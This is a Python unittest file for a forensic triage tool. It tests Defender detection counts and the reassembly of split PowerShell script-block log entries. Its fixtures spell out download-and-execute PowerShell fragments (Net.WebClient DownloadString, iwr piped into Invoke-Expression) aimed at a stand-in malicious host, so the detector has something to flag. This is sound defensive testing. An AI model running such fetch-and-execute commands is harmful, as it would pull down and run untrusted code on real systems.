"""Windows records in the traces module: Defender detection counts, PowerShell
script blocks split into parts, the Win+R history time, where PowerShell is
started from, and which folders the download-origin check walks.

Changes contributed by malnwaihi (pull request #52)."""
import os
import sys
import types
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from zbtriage.modules import traces  # noqa: E402
from zbtriage.result import EV_COMMAND  # noqa: E402
from test_traces import BAD, DEF, PSL, run  # noqa: E402


class TestDefenderCounts(unittest.TestCase):
    def test_a_detection_and_its_action_are_one_find(self):
        rows = [
            {"Id": 1117, "Time": "2026-10-18T01:02:23",
             "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Quarantine"}},
            {"Id": 1116, "Time": "2026-10-18T01:02:22",
             "Data": {"Threat Name": "Trojan:Win32/Fixture"}},
        ]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)
        self.assertIn("Quarantine", lead)

    def test_an_action_record_alone_still_counts_once(self):
        rows = [{"Id": 1117, "Time": "2026-10-18T01:02:23",
                 "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Remove"}}]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)

    def test_ranking_follows_detections_not_records(self):
        rows = []
        for n in range(2):          # two detections of A, each with its action record
            rows += [{"Id": 1117, "Time": "2026-10-18T01:0{}:01".format(n), "Data": {"Threat Name": "A"}},
                     {"Id": 1116, "Time": "2026-10-18T01:0{}:00".format(n), "Data": {"Threat Name": "A"}}]
        rows += [{"Id": 1116, "Time": "2026-10-17T01:00:0{}".format(n), "Data": {"Threat Name": "B"}}
                 for n in range(3)]  # three detections of B, no action records
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'B' x3; 'A' x2", lead)


def _part(number, total, text, block="blk-1"):
    return {"Id": 4104, "Time": "2026-10-22T18:00:0{}".format(number),
            "Data": {"p0": str(number), "p1": str(total), "p2": text, "p3": block, "p4": ""}}


class TestPowerShellParts(unittest.TestCase):
    def test_parts_go_back_in_their_numbered_order(self):
        url = "https://{}/a".format(BAD)
        rows = [_part(3, 3, "'); Invoke-Expression $c"),
                _part(1, 3, "$c = (New-Object Net.WebClient).Down"),
                _part(2, 3, "loadString('" + url)]
        r = run(events={PSL: rows})
        self.assertEqual([(h.indicator, h.evidence) for h in r.hits], [(BAD, EV_COMMAND)])
        self.assertEqual(len(r.leads), 1)
        self.assertIn("DownloadString('" + url, r.leads[0].what)

    def test_a_name_cut_across_two_parts_is_found(self):
        half = len(BAD) // 2
        rows = [_part(2, 2, BAD[half:] + "/x')"), _part(1, 2, "iwr ('https://" + BAD[:half])]
        r = run(events={PSL: rows})
        self.assertEqual([h.indicator for h in r.hits], [BAD])

    def test_a_command_cut_across_two_parts_is_a_lead(self):
        rows = [_part(2, 2, "pression (iwr 'https://ordinary.example/s')"),
                _part(1, 2, "Invoke-Ex")]
        r = run(events={PSL: rows})
        self.assertEqual(len(r.leads), 1)
        self.assertIn("downloaded and ran", r.leads[0].what)
